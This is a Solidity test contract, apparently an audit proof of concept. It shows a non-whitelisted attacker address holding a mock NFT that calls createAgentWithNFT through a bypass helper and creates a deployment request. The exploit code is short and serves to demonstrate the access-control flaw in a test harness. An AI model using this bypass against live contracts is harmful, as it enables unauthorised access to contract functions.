// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");

        bytes32 pid = bytes32(uint256(0x123456));
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithNFT(bytes32,string,address,string,uint256)")),
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            1
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "no agent/deployment request created for attacker"
        );
    }
}
